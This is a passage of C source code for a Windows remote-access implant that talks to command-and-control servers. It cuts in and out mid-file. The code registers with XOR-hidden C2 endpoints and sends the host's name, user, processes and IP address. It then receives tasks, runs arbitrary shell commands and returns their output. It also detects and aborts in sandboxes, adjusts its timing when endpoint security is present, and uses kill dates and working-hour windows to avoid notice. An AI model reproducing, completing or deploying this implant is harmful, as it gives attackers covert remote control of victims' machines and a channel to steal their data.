    if (pwszExtra) HeapFree(GetProcessHeap(), 0, pwszExtra);
    if (pExtraHeader) { SecureZeroMemory(pExtraHeader, strlen(pExtraHeader)); HeapFree(GetProcessHeap(), 0, pExtraHeader); }
    if (pTransformBuf) { SecureZeroMemory(pTransformBuf, strlen(pTransformBuf)); HeapFree(GetProcessHeap(), 0, pTransformBuf); }
    return bRet;
}

// =============================================
// HTTP POST with endpoint failover
// Tries the current endpoint, then rotates through the list.
// =============================================
static BOOL HttpPost(PCHAR szPath, PBYTE pBody, DWORD dwBodyLen, PBYTE* ppResponse, DWORD* pdwResponseLen) {
    if (g_dwEndpointCount == 0) return FALSE;

    for (DWORD attempt = 0; attempt < g_dwEndpointCount; attempt++) {
        if (g_hConnect && HttpPostOnce(szPath, pBody, dwBodyLen, ppResponse, pdwResponseLen))
            return TRUE;
        if (!TransportFailover()) break;
    }
    return FALSE;
}

// =============================================
// Parse one URL ("https://host:port/path" or "host") into an endpoint
// =============================================
static BOOL ParseEndpoint(PCHAR pUrl, PC2_ENDPOINT pEndpoint) {
    while (*pUrl == ' ' || *pUrl == '\t') pUrl++;
    if (*pUrl == '\0') return FALSE;

    CHAR szHost[256] = { 0 };
    INTERNET_PORT nPort = INTERNET_DEFAULT_HTTPS_PORT;
    BOOL bHttps = TRUE;

    PCHAR pHost = pUrl;
    if (strncmp(pHost, "https://", 8) == 0) {
        pHost += 8;
    } else if (strncmp(pHost, "http://", 7) == 0) {
        pHost += 7;
        nPort = INTERNET_DEFAULT_HTTP_PORT;
        bHttps = FALSE;
    }

    PCHAR pColon = strchr(pHost, ':');
    PCHAR pSlash = strchr(pHost, '/');
    DWORD dwHostLen;
    if (pColon && (!pSlash || pColon < pSlash)) {
        dwHostLen = (DWORD)(pColon - pHost);
        nPort = (INTERNET_PORT)atoi(pColon + 1);
    } else {
        dwHostLen = pSlash ? (DWORD)(pSlash - pHost) : (DWORD)strlen(pHost);
    }
    if (dwHostLen == 0 || dwHostLen >= sizeof(szHost)) return FALSE;
    memcpy(szHost, pHost, dwHostLen);

    memset(pEndpoint, 0, sizeof(C2_ENDPOINT));
    MultiByteToWideChar(CP_UTF8, 0, szHost, -1, pEndpoint->wszHost, 256);
    pEndpoint->nPort = nPort;
    pEndpoint->bHttps = bHttps;
    return TRUE;
}

// =============================================
// TransportSetServerURL - resolve endpoint list into config
// Uses the XOR-encoded build-time URL list when present; otherwise
// falls back to the C2_SERVER_URL / C2_FALLBACK_URLS macros.
// =============================================
VOID TransportSetServerURL(PIMPLANT_CONFIG pConfig) {
#ifdef PROFILE_C2_URL_LEN
    DWORD dwLen = PROFILE_C2_URL_LEN;
    if (dwLen >= sizeof(pConfig->szServerURL))
        dwLen = sizeof(pConfig->szServerURL) - 1;
    memcpy(pConfig->szServerURL, g_EncC2URL, dwLen);
    DecryptProfileString(pConfig->szServerURL, dwLen);
    pConfig->szServerURL[dwLen] = '\0';
#else
    snprintf(pConfig->szServerURL, sizeof(pConfig->szServerURL), "%s%s%s",
             C2_SERVER_URL, C2_FALLBACK_URLS[0] ? "," : "", C2_FALLBACK_URLS);
#endif
}

// =============================================
// TransportInit - Setup WinHTTP session + endpoint list
// =============================================
BOOL TransportInit(PIMPLANT_CONFIG pConfig) {
    memcpy(&g_Config, pConfig, sizeof(IMPLANT_CONFIG));

    // Parse comma-separated endpoint list (failover order)
    g_dwEndpointCount = 0;
    PCHAR pList = g_Config.szServerURL;
    while (*pList && g_dwEndpointCount < MAX_C2_ENDPOINTS) {
        PCHAR pComma = strchr(pList, ',');
        DWORD dwLen = pComma ? (DWORD)(pComma - pList) : (DWORD)strlen(pList);
        if (dwLen >= sizeof(g_Config.szServerURL)) dwLen = sizeof(g_Config.szServerURL) - 1;

        CHAR szEntry[256] = { 0 };
        memcpy(szEntry, pList, dwLen);
        while (dwLen > 0 && (szEntry[dwLen - 1] == ' ' || szEntry[dwLen - 1] == '\t'))
            szEntry[--dwLen] = '\0';

        if (ParseEndpoint(szEntry, &g_Endpoints[g_dwEndpointCount]))
            g_dwEndpointCount++;

        if (!pComma) break;
        pList = pComma + 1;
    }
    if (g_dwEndpointCount == 0) return FALSE;

    g_hSession = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                             WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!g_hSession) return FALSE;

    if (!ConnectEndpoint(0)) return FALSE;

    return TRUE;
}

// =============================================
// Pick a random URI from a profile-generated XOR/NUL-separated list,
// decrypt it into pOut and return it.
// =============================================
static PCHAR PickProfileURI(const CHAR* pEncList, DWORD dwCount, PCHAR pOut, DWORD dwOutSize) {
    if (!pEncList || dwCount == 0 || !pOut || dwOutSize == 0) return NULL;

    DWORD dwPick = (GetTickCount() ^ (DWORD)(ULONG_PTR)pEncList ^ (GetCurrentProcessId() << 4)) % dwCount;
    const CHAR* p = pEncList;
    for (DWORD i = 0; i < dwPick; i++) {
        while (*p) p++;
        p++;
    }
    DWORD dwLen = 0;
    while (p[dwLen] && dwLen + 1 < dwOutSize) dwLen++;
    if (dwLen == 0) return NULL;

    memcpy(pOut, p, dwLen);
    pOut[dwLen] = '\0';
    DecryptProfileString(pOut, dwLen);
    return pOut;
}

// =============================================
// TransportRegister - RSA key exchange + registration
// =============================================
BOOL TransportRegister(PSESSION pSession) {

    // 1. Generate random AES-256 session key
    BCryptGenRandom(NULL, pSession->bSessionKey, AES_KEY_SIZE, BCRYPT_USE_SYSTEM_PREFERRED_RNG);

    // 2. Compute KeyID = SHA256(session_key)[:8]
    ComputeKeyID(pSession->bSessionKey, pSession->bKeyID);

    // 3. Collect system info
    CHAR szHostname[256] = { 0 }, szUsername[256] = { 0 }, szOS[32] = { 0 };
    CHAR szArch[16] = { 0 }, szProcessName[MAX_PATH] = { 0 }, szIP[64] = { 0 };
    DWORD dwPID = 0;
    CollectSysInfo(szHostname, szUsername, szOS, szArch, &dwPID, szProcessName, szIP);

    // 4. Msgpack serialize registration
    BYTE bMsgpack[2048] = { 0 };
    DWORD dwMsgpackLen = MsgpackEncodeRegistration(szHostname, szUsername, szOS, szArch,
                                                    dwPID, szProcessName, szIP, GetImplantID(),
                                                    bMsgpack, sizeof(bMsgpack));

    // 5. Hybrid key exchange: RSA-OAEP encrypt the 32-byte session key,
    //    AES-256-GCM encrypt the registration payload under that key.
    //    Wire format: [2-byte big-endian rsaLen][rsaBlob][aesBlob]
    PBYTE pRsaBlob = NULL;
    DWORD dwRsaLen = 0;
    if (!RsaOaepEncrypt(g_Config.bServerPubKey, g_Config.dwServerPubKeyLen,
                        pSession->bSessionKey, AES_KEY_SIZE, &pRsaBlob, &dwRsaLen))
        return FALSE;

    PBYTE pAesBlob = NULL;
    DWORD dwAesLen = 0;
    if (!AesGcmEncrypt(pSession->bSessionKey, bMsgpack, dwMsgpackLen, &pAesBlob, &dwAesLen)) {
        HeapFree(GetProcessHeap(), 0, pRsaBlob);
        return FALSE;
    }

    DWORD dwBlobLen = 2 + dwRsaLen + dwAesLen;
    PBYTE pBlob = (PBYTE)HeapAlloc(GetProcessHeap(), 0, dwBlobLen);
    if (!pBlob) {
        HeapFree(GetProcessHeap(), 0, pRsaBlob);
        HeapFree(GetProcessHeap(), 0, pAesBlob);
        return FALSE;
    }
    pBlob[0] = (BYTE)((dwRsaLen >> 8) & 0xFF);
    pBlob[1] = (BYTE)(dwRsaLen & 0xFF);
    memcpy(pBlob + 2, pRsaBlob, dwRsaLen);
    memcpy(pBlob + 2 + dwRsaLen, pAesBlob, dwAesLen);
    HeapFree(GetProcessHeap(), 0, pRsaBlob);
    HeapFree(GetProcessHeap(), 0, pAesBlob);

    // 6. Build envelope
    BYTE bEnvelope[4096] = { 0 };
    BYTE bEmptyKeyID[SESSION_KEYID_SIZE] = { 0 };
    DWORD dwEnvLen = BuildEnvelope(PHANTOM_PROTOCOL_VERSION, MSG_REGISTER_REQUEST,
                                    bEmptyKeyID, pBlob, dwBlobLen, bEnvelope);
    HeapFree(GetProcessHeap(), 0, pBlob);

    // 8. Wrap in JSON
    CHAR szJson[16384] = { 0 };
    DWORD dwJsonLen = WrapForHTTP(bEnvelope, dwEnvLen, szJson, sizeof(szJson));
    if (dwJsonLen == 0) return FALSE;

    // 9. POST to /api/v1/auth (decrypted at runtime)
    PBYTE pResponse = NULL;
    DWORD dwResponseLen = 0;
    CHAR szRegURI[128] = { 0 };
    BOOL bPostOk = FALSE;
#ifdef PROFILE_REGISTER_URI_COUNT
    if (PickProfileURI(g_EncRegisterURIList, PROFILE_REGISTER_URI_COUNT, szRegURI, sizeof(szRegURI)))
        bPostOk = HttpPost(szRegURI, (PBYTE)szJson, dwJsonLen, &pResponse, &dwResponseLen);
#else
    memcpy(szRegURI, g_EncRegisterURI, ENC_REGISTER_URI_LEN + 1);
    DecryptProfileString(szRegURI, ENC_REGISTER_URI_LEN);
    bPostOk = HttpPost(szRegURI, (PBYTE)szJson, dwJsonLen, &pResponse, &dwResponseLen);
#endif
    ZeroString(szRegURI, sizeof(szRegURI) - 1);
    if (!bPostOk) return FALSE;

    // 10. Parse response: JSON → base64 → envelope → AES-GCM decrypt → msgpack
    if (!pResponse || dwResponseLen == 0) {
        if (pResponse) HeapFree(GetProcessHeap(), 0, pResponse);
        return FALSE;
    }

    CHAR szMarker[16]; memcpy(szMarker, g_EncDataMarker, ENC_DATA_MARKER_LEN + 1);
    DecryptString(szMarker, ENC_DATA_MARKER_LEN);
    PCHAR pDataStart = strstr((PCHAR)pResponse, szMarker);
    ZeroString(szMarker, ENC_DATA_MARKER_LEN);
    if (!pDataStart) { HeapFree(GetProcessHeap(), 0, pResponse); return FALSE; }
    pDataStart += ENC_DATA_MARKER_LEN;

    PCHAR pDataEnd = strchr(pDataStart, '"');
    if (!pDataEnd) { HeapFree(GetProcessHeap(), 0, pResponse); return FALSE; }

    DWORD dwB64Len = (DWORD)(pDataEnd - pDataStart);
    BYTE bEnvBuf[4096] = { 0 };
    DWORD dwRespEnvLen = Base64Decode(pDataStart, dwB64Len, bEnvBuf, sizeof(bEnvBuf));
    HeapFree(GetProcessHeap(), 0, pResponse);

    if (dwRespEnvLen < 14) return FALSE;

    BYTE bRespType = bEnvBuf[1];
    if (bRespType != MSG_REGISTER_RESPONSE) return FALSE;

    DWORD dwPayloadLen = (bEnvBuf[10] << 24) | (bEnvBuf[11] << 16) | (bEnvBuf[12] << 8) | bEnvBuf[13];
    if (14 + dwPayloadLen > dwRespEnvLen) return FALSE;

    PBYTE pEncPayload2 = bEnvBuf + 14;
    PBYTE pDecrypted = NULL;
    DWORD dwDecryptedLen = 0;
    if (!AesGcmDecrypt(pSession->bSessionKey, pEncPayload2, dwPayloadLen, &pDecrypted, &dwDecryptedLen))
        return FALSE;

    INT nSleep = 10, nJitter = 20;
    CHAR szName[64] = { 0 };
    BOOL bParsed = MsgpackParseRegisterResponse(pDecrypted, dwDecryptedLen,
        pSession->szAgentID, sizeof(pSession->szAgentID),
        szName, sizeof(szName), &nSleep, &nJitter);
    HeapFree(GetProcessHeap(), 0, pDecrypted);

    if (bParsed) {
        strncpy(pSession->szAgentName, szName, sizeof(pSession->szAgentName) - 1);
        pSession->dwSleepMs = (DWORD)(nSleep * 1000);
        pSession->dwJitterPct = (DWORD)nJitter;
    } else {
        strcpy(pSession->szAgentID, "unknown");
        pSession->dwSleepMs = g_Config.dwSleepMs;
        pSession->dwJitterPct = g_Config.dwJitterPct;
    }
    pSession->bRegistered = TRUE;
    return TRUE;
}

// =============================================
// TransportCheckIn - Send results, receive tasks
// All buffers heap-allocated to support large output (screenshots etc.)
// =============================================
BOOL TransportCheckIn(PSESSION pSession, PC2_RESULT pResults, DWORD dwResultCount,
                      PC2_TASK* ppTasks, DWORD* pdwTaskCount) {

    // 1. Calculate payload size: base + per-result overhead + output data
    DWORD dwPayloadSize = 256; // base (agent_id key/val + map header + results key)
    for (DWORD i = 0; i < dwResultCount; i++) {
        dwPayloadSize += 256; // per-result overhead (keys + uuid strings + map headers)
        if (pResults[i].pOutput && pResults[i].dwOutputLen > 0)
            dwPayloadSize += pResults[i].dwOutputLen;
    }
    dwPayloadSize += 64; // safety

    PBYTE pPayload = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, dwPayloadSize);
    if (!pPayload) return FALSE;

    DWORD offset = 0;
    DWORD aidLen = (DWORD)strlen(pSession->szAgentID);

    // fixmap with 2 keys: agent_id + results
    pPayload[offset++] = 0x82;

    // key: "agent_id" (8 chars → fixstr)
    pPayload[offset++] = 0xA8;
    memcpy(pPayload + offset, "agent_id", 8); offset += 8;
    // val: agent_id string (36 chars → str8)
    pPayload[offset++] = 0xD9;
    pPayload[offset++] = (BYTE)aidLen;
    memcpy(pPayload + offset, pSession->szAgentID, aidLen); offset += aidLen;

    // key: "results" (7 chars → fixstr)
    pPayload[offset++] = 0xA7;
    memcpy(pPayload + offset, "results", 7); offset += 7;

    // val: fixarray of results
    DWORD n = (dwResultCount > 15) ? 15 : dwResultCount;
    pPayload[offset++] = 0x90 | (BYTE)n;

    for (DWORD i = 0; i < n; i++) {
        PC2_RESULT res = &pResults[i];
        BOOL bHasOut = (res->pOutput && res->dwOutputLen > 0);
        BOOL bHasErr = (res->szError[0] != '\0');
        BYTE fields = 2 + (bHasOut ? 1 : 0) + (bHasErr ? 1 : 0);

        pPayload[offset++] = 0x80 | fields;

        // task_id
        pPayload[offset++] = 0xA7;
        memcpy(pPayload + offset, "task_id", 7); offset += 7;
        DWORD tidLen = (DWORD)strlen(res->szTaskID);
        pPayload[offset++] = 0xD9; pPayload[offset++] = (BYTE)tidLen;
        memcpy(pPayload + offset, res->szTaskID, tidLen); offset += tidLen;

        // agent_id
        pPayload[offset++] = 0xA8;
        memcpy(pPayload + offset, "agent_id", 8); offset += 8;
        pPayload[offset++] = 0xD9; pPayload[offset++] = (BYTE)aidLen;
        memcpy(pPayload + offset, pSession->szAgentID, aidLen); offset += aidLen;

        // output (binary)
        if (bHasOut) {
            pPayload[offset++] = 0xA6;
            memcpy(pPayload + offset, "output", 6); offset += 6;
            DWORD outLen = res->dwOutputLen;
            if (outLen > 65535) outLen = 65535;
            if (outLen <= 255) {
                pPayload[offset++] = 0xC4; pPayload[offset++] = (BYTE)outLen;
            } else {
                pPayload[offset++] = 0xC5;
                pPayload[offset++] = (BYTE)(outLen >> 8);
                pPayload[offset++] = (BYTE)(outLen & 0xFF);
            }
            memcpy(pPayload + offset, res->pOutput, outLen); offset += outLen;
        }

        // error (string)
        if (bHasErr) {
            pPayload[offset++] = 0xA5;
            memcpy(pPayload + offset, "error", 5); offset += 5;
            DWORD errLen = (DWORD)strlen(res->szError);
            if (errLen <= 31) {
                pPayload[offset++] = 0xA0 | (BYTE)errLen;
            } else {
                pPayload[offset++] = 0xD9; pPayload[offset++] = (BYTE)errLen;
            }
            memcpy(pPayload + offset, res->szError, errLen); offset += errLen;
        }
    }

    // 2. AES-GCM encrypt
    PBYTE pEncPayload = NULL;
    DWORD dwEncLen = 0;
    if (!AesGcmEncrypt(pSession->bSessionKey, pPayload, offset, &pEncPayload, &dwEncLen)) {
        HeapFree(GetProcessHeap(), 0, pPayload);
        return FALSE;
    }
    HeapFree(GetProcessHeap(), 0, pPayload);

    // 3. Build envelope (heap)
    DWORD dwEnvSize = 14 + dwEncLen + 4;
    PBYTE pEnvelope = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, dwEnvSize);
    if (!pEnvelope) { HeapFree(GetProcessHeap(), 0, pEncPayload); return FALSE; }
    DWORD dwEnvLen = BuildEnvelope(PHANTOM_PROTOCOL_VERSION, MSG_CHECKIN,
                                    pSession->bKeyID, pEncPayload, dwEncLen, pEnvelope);
    HeapFree(GetProcessHeap(), 0, pEncPayload);

    // 4. Base64 encode (heap)
    DWORD dwB64Size = (dwEnvLen * 4 / 3) + 8;
    PCHAR pBase64 = (PCHAR)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, dwB64Size);
    if (!pBase64) { HeapFree(GetProcessHeap(), 0, pEnvelope); return FALSE; }
    Base64Encode(pEnvelope, dwEnvLen, pBase64, dwB64Size);
    HeapFree(GetProcessHeap(), 0, pEnvelope);

    // 5. Wrap in JSON (heap)
    DWORD dwJsonSize = (DWORD)strlen(pBase64) + 64;
    PCHAR pJson = (PCHAR)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, dwJsonSize);
    if (!pJson) { HeapFree(GetProcessHeap(), 0, pBase64); return FALSE; }
    sprintf_s(pJson, dwJsonSize, "{\"data\":\"%s\",\"ts\":%lld}", pBase64, (long long)time(NULL));
    HeapFree(GetProcessHeap(), 0, pBase64);

    // 6. POST to /api/v1/status
    PBYTE pResponse = NULL;
    DWORD dwResponseLen = 0;
    CHAR szChkURI[128] = { 0 };
    BOOL bChkOk = FALSE;
#ifdef PROFILE_CHECKIN_URI_COUNT
    if (PickProfileURI(g_EncCheckInURIList, PROFILE_CHECKIN_URI_COUNT, szChkURI, sizeof(szChkURI)))
        bChkOk = HttpPost(szChkURI, (PBYTE)pJson, (DWORD)strlen(pJson), &pResponse, &dwResponseLen);
#else
    memcpy(szChkURI, g_EncCheckInURI, ENC_CHECKIN_URI_LEN + 1);
    DecryptProfileString(szChkURI, ENC_CHECKIN_URI_LEN);
    bChkOk = HttpPost(szChkURI, (PBYTE)pJson, (DWORD)strlen(pJson), &pResponse, &dwResponseLen);
#endif
    ZeroString(szChkURI, sizeof(szChkURI) - 1);
    HeapFree(GetProcessHeap(), 0, pJson);
    if (!bChkOk) return FALSE;

    // 7. Parse tasks from response. A response without the C2 envelope (for
    // example the decoy page returned when the server no longer knows our
    // session after a restart) is treated as a failure so the caller can
    // re-register instead of silently believing the check-in succeeded.
    if (ppTasks) *ppTasks = NULL;
    if (pdwTaskCount) *pdwTaskCount = 0;
    if (!pResponse || dwResponseLen == 0) {
        if (pResponse) HeapFree(GetProcessHeap(), 0, pResponse);
        return FALSE;
    }

    PCHAR pDataStart2 = strstr((PCHAR)pResponse, "\"data\":\"");
    if (!pDataStart2) {
        HeapFree(GetProcessHeap(), 0, pResponse);
        return FALSE;
    }
    pDataStart2 += 8;
    PCHAR pDataEnd2 = strchr(pDataStart2, '"');
    if (!pDataEnd2) {
        HeapFree(GetProcessHeap(), 0, pResponse);
        return FALSE;
    }

    DWORD dwB64Len2 = (DWORD)(pDataEnd2 - pDataStart2);
    DWORD dwEnvBufSize = 8192;
    PBYTE pEnvBuf2 = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, dwEnvBufSize);
    if (!pEnvBuf2) { HeapFree(GetProcessHeap(), 0, pResponse); return FALSE; }
    DWORD dwEnvLen2 = Base64Decode(pDataStart2, dwB64Len2, pEnvBuf2, dwEnvBufSize);
    HeapFree(GetProcessHeap(), 0, pResponse);

    if (dwEnvLen2 < 14) {
        HeapFree(GetProcessHeap(), 0, pEnvBuf2);
        return FALSE;
    }

    DWORD dwPayloadLen2 = (pEnvBuf2[10] << 24) | (pEnvBuf2[11] << 16) | (pEnvBuf2[12] << 8) | pEnvBuf2[13];
    if (14 + dwPayloadLen2 > dwEnvLen2) {
        HeapFree(GetProcessHeap(), 0, pEnvBuf2);
        return FALSE;
    }

    PBYTE pDecrypted2 = NULL; DWORD dwDecryptedLen2 = 0;
    if (!AesGcmDecrypt(pSession->bSessionKey, pEnvBuf2 + 14, dwPayloadLen2, &pDecrypted2, &dwDecryptedLen2)) {
        HeapFree(GetProcessHeap(), 0, pEnvBuf2);
        return FALSE;
    }
    HeapFree(GetProcessHeap(), 0, pEnvBuf2);

    C2_TASK taskBuf[16] = { 0 };
    DWORD dwParsedTasks = 0;
    MsgpackParseCheckInResponse(pDecrypted2, dwDecryptedLen2, taskBuf, 16, &dwParsedTasks);
    HeapFree(GetProcessHeap(), 0, pDecrypted2);

    if (dwParsedTasks > 0 && ppTasks) {
        *ppTasks = (PC2_TASK)HeapAlloc(GetProcessHeap(), 0, sizeof(C2_TASK) * dwParsedTasks);
        if (*ppTasks) memcpy(*ppTasks, taskBuf, sizeof(C2_TASK) * dwParsedTasks);
    } else if (ppTasks) {
        *ppTasks = NULL;
    }
    if (pdwTaskCount) *pdwTaskCount = dwParsedTasks;

    return TRUE;
}

// =============================================
// TransportCleanup
// =============================================
VOID TransportCleanup(VOID) {
    if (g_hConnect) WinHttpCloseHandle(g_hConnect);
    if (g_hSession) WinHttpCloseHandle(g_hSession);
    g_hConnect = NULL;
    g_hSession = NULL;
}

// =============================================
// Sleep with jitter
// =============================================
static VOID SleepWithJitter(DWORD dwSleepMs, DWORD dwJitterPct) {
    if (dwJitterPct > 0) {
        DWORD dwJitter = (dwSleepMs * dwJitterPct) / 100;
        DWORD dwMin = dwSleepMs - dwJitter;
        DWORD dwMax = dwSleepMs + dwJitter;
        dwSleepMs = dwMin + (GetTickCount() % (dwMax - dwMin + 1));
    }
    MaskedSleep(dwSleepMs);
}

// =============================================
// Kill date check
// =============================================
static BOOL KillDateExpired(PCHAR szKillDate) {
    if (szKillDate[0] == '\0') return FALSE;
    SYSTEMTIME st; GetSystemTime(&st);
    CHAR szNow[16];
    sprintf(szNow, "%04d-%02d-%02d", st.wYear, st.wMonth, st.wDay);
    return strcmp(szNow, szKillDate) > 0;
}

// =============================================
// Working hours check ("HH:MM-HH:MM", local time, overnight supported)
// =============================================
static BOOL WorkingTimeAllows(PCHAR szWindow) {
    if (!szWindow || szWindow[0] == '\0') return TRUE;
    int sh = 0, sm = 0, eh = 0, em = 0;
    if (sscanf(szWindow, "%d:%d-%d:%d", &sh, &sm, &eh, &em) != 4) return TRUE;
    SYSTEMTIME st; GetLocalTime(&st);
    int now = st.wHour * 60 + st.wMinute;
    int start = sh * 60 + sm, end = eh * 60 + em;
    if (start <= end) return now >= start && now <= end;
    return now >= start || now <= end; // overnight window
}

// =============================================
// Token helpers (TASK_TOKEN)
// =============================================
static HANDLE g_hImpersonationToken = NULL;

static BOOL GetTokenUserString(HANDLE hToken, PCHAR pOut, DWORD dwOutSize) {
    BYTE buf[512] = { 0 };
    DWORD len = 0;
    if (!hToken) return FALSE;
    if (!GetTokenInformation(hToken, TokenUser, buf, sizeof(buf), &len)) return FALSE;
    TOKEN_USER* ptu = (TOKEN_USER*)buf;
    CHAR name[128] = { 0 }, domain[128] = { 0 };
    DWORD cchName = sizeof(name), cchDomain = sizeof(domain);
    SID_NAME_USE use;
    if (!LookupAccountSidA(NULL, ptu->User.Sid, name, &cchName, domain, &cchDomain, &use))
        return FALSE;
    if (domain[0])
        snprintf(pOut, dwOutSize, "%s\\%s", domain, name);
    else
        snprintf(pOut, dwOutSize, "%s", name);
    return TRUE;
}

// =============================================
// ImplantMain - Main agent loop
// =============================================
VOID ImplantMain(PIMPLANT_CONFIG pConfig) {

    SESSION session = { 0 };

    // Bail out of sandbox/analysis environments before touching the network
    DWORD dwSandbox = DetectSandbox();
    if (IsSandboxed(dwSandbox)) {
        IMPLANT_PRINT("[!] Sandbox/analysis environment detected (0x%lX) - aborting\n", dwSandbox);
        return;
    }

    // Adapt pacing when an EDR/AV is resident: random pre-registration delay
    // and wider beacon jitter to avoid fixed-interval patterns.
    DWORD dwEdr = DetectEdr();
    if (dwEdr) {
        DWORD dwDelay = 1500 + (GetTickCount() % 2500);
        IMPLANT_PRINT("[!] EDR mask 0x%lX - adaptive pacing (pre-register delay %lu ms)\n", dwEdr, dwDelay);
        MaskedSleep(dwDelay);
    }

    if (!TransportInit(pConfig)) return;

    // Hold registration while outside the configured working-hours window
    while (!WorkingTimeAllows(pConfig->szWorkingTime)) {
        if (KillDateExpired(pConfig->szKillDate)) {
            TransportCleanup();
            return;
        }
        MaskedSleep(60000);
    }

    // Register, retrying with jittered sleep across endpoints until reachable
    while (!TransportRegister(&session)) {
        if (KillDateExpired(pConfig->szKillDate)) {
            TransportCleanup();
            return;
        }
        SleepWithJitter(pConfig->dwSleepMs, pConfig->dwJitterPct);
    }

    // Results carried between iterations: execute this cycle, send next cycle
    C2_RESULT results[16] = { 0 };
    DWORD dwResultCount = 0;
    DWORD dwCheckInFails = 0;

    // Main loop: check in (with pending results) → get tasks → execute → sleep → repeat
    while (TRUE) {

        // Check kill date
        if (KillDateExpired(pConfig->szKillDate)) break;

        // Respect configured working hours: off-hours -> sleep and retry
        if (!WorkingTimeAllows(pConfig->szWorkingTime)) {
            MaskedSleep(60000);
            continue;
        }

        PC2_TASK pTasks = NULL;
        DWORD dwTaskCount = 0;
        if (TransportCheckIn(&session, results, dwResultCount, &pTasks, &dwTaskCount)) {
            dwCheckInFails = 0;

            // Free previous result output buffers now that we've sent them
            for (DWORD j = 0; j < dwResultCount; j++) {
                if (results[j].pOutput && results[j].dwOutputLen > 0)
                    HeapFree(GetProcessHeap(), 0, results[j].pOutput);
            }
            memset(results, 0, sizeof(results));
            dwResultCount = 0;

            // Execute new tasks, collect results for next check-in
            for (DWORD i = 0; i < dwTaskCount && i < 16; i++) {
                C2_RESULT* res = &results[dwResultCount];
                strcpy(res->szTaskID, pTasks[i].szTaskID);
                strcpy(res->szAgentID, session.szAgentID);

                switch (pTasks[i].bType) {
                    // ── SHELL ────────────────────────────────────────
                    case TASK_SHELL: {
                        if (pTasks[i].dwArgCount > 0) {
                            CHAR szPrefix[16]; memcpy(szPrefix, g_EncCmdExe, ENC_CMD_EXE_LEN + 1);
                            DecryptString(szPrefix, ENC_CMD_EXE_LEN);
                            CHAR szCmd[1024];
                            sprintf(szCmd, "%s%s", szPrefix, pTasks[i].szArgs[0]);
                            ZeroString(szPrefix, ENC_CMD_EXE_LEN);

                            HANDLE hReadPipe = NULL, hWritePipe = NULL;
                            SECURITY_ATTRIBUTES sa = { sizeof(SECURITY_ATTRIBUTES), NULL, TRUE };
                            if (CreatePipe(&hReadPipe, &hWritePipe, &sa, 0)) {
                                SetHandleInformation(hReadPipe, HANDLE_FLAG_INHERIT, 0);

                                STARTUPINFOA si  = { 0 };
                                si.cb            = sizeof(STARTUPINFOA);
                                si.dwFlags       = STARTF_USESTDHANDLES;
                                si.hStdOutput    = hWritePipe;
                                si.hStdError     = hWritePipe;

                                PROCESS_INFORMATION pi = { 0 };
                                if (CreateProcessA(NULL, szCmd, NULL, NULL, TRUE,
                                    CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
                                    CloseHandle(hWritePipe); hWritePipe = NULL;
                                    WaitForSingleObject(pi.hProcess, 30000);

                                    // Dynamic read loop — handles large output
                                    DWORD dwCapacity = 65536, dwTotal = 0, dwRead = 0;
                                    PBYTE pOut = (PBYTE)HeapAlloc(GetProcessHeap(), 0, dwCapacity);
                                    while (pOut && ReadFile(hReadPipe, pOut + dwTotal,
                                            dwCapacity - dwTotal - 1, &dwRead, NULL) && dwRead > 0) {
                                        dwTotal += dwRead;
                                        if (dwTotal + 4096 >= dwCapacity) {
                                            dwCapacity *= 2;
                                            PBYTE pNew = (PBYTE)HeapReAlloc(GetProcessHeap(), 0, pOut, dwCapacity);
                                            if (!pNew) break;
                                            pOut = pNew;
                                        }
                                    }
                                    res->pOutput = pOut;
                                    res->dwOutputLen = dwTotal;
                                    CloseHandle(pi.hProcess);
                                    CloseHandle(pi.hThread);
                                } else {
                                    strcpy(res->szError, "CreateProcess failed");
                                }

                                if (hWritePipe) CloseHandle(hWritePipe);
                                CloseHandle(hReadPipe);
                            }
                        }
                        dwResultCount++;
                        break;
                    }

                    // ── CD ───────────────────────────────────────────
                    case TASK_CD: {
                        if (pTasks[i].dwArgCount > 0) {
                            if (SetCurrentDirectoryA(pTasks[i].szArgs[0])) {
                                CHAR szCwd[MAX_PATH] = {0};
                                GetCurrentDirectoryA(MAX_PATH, szCwd);
                                DWORD len = (DWORD)strlen(szCwd);
                                res->pOutput = (PBYTE)HeapAlloc(GetProcessHeap(), 0, len + 1);
                                memcpy(res->pOutput, szCwd, len);
                                res->dwOutputLen = len;
                            } else {
                                sprintf(res->szError, "cd: cannot access '%s' (err %lu)",
                                    pTasks[i].szArgs[0], GetLastError());
                            }
                        } else {
                            strcpy(res->szError, "cd: path required");
                        }
                        dwResultCount++;
                        break;
                    }

                    // ── PROCESS LIST ─────────────────────────────────
                    case TASK_PROCESSLIST: {
                        DWORD dwCap = 65536, dwOff = 0;
                        PBYTE pOut = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, dwCap);
                        if (pOut) {
                            dwOff += sprintf((CHAR*)pOut + dwOff,
                                "%-40s %6s %6s %6s\n", "NAME", "PID", "PPID", "THREADS");
                            dwOff += sprintf((CHAR*)pOut + dwOff,
                                "%-40s %6s %6s %6s\n",
                                "----------------------------------------", "------", "------", "-------");
                            PROCESSENTRY32W pe = { .dwSize = sizeof(PROCESSENTRY32W) };
                            HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
                            if (hSnap != INVALID_HANDLE_VALUE) {
                                if (Process32FirstW(hSnap, &pe)) {
                                    do {
                                        CHAR szName[256] = {0};
                                        WideCharToMultiByte(CP_UTF8, 0, pe.szExeFile, -1,
                                            szName, sizeof(szName), NULL, NULL);
                                        if (dwOff + 128 < dwCap)
                                            dwOff += sprintf((CHAR*)pOut + dwOff,
                                                "%-40s %6lu %6lu %6lu\n",
                                                szName, pe.th32ProcessID,
                                                pe.th32ParentProcessID, pe.cntThreads);
                                    } while (Process32NextW(hSnap, &pe));
                                }
                                CloseHandle(hSnap);
                            }
                            res->pOutput = pOut;
                            res->dwOutputLen = dwOff;
                        }
                        dwResultCount++;
                        break;
                    }

                    // ── IFCONFIG ─────────────────────────────────────
                    case TASK_IFCONFIG: {
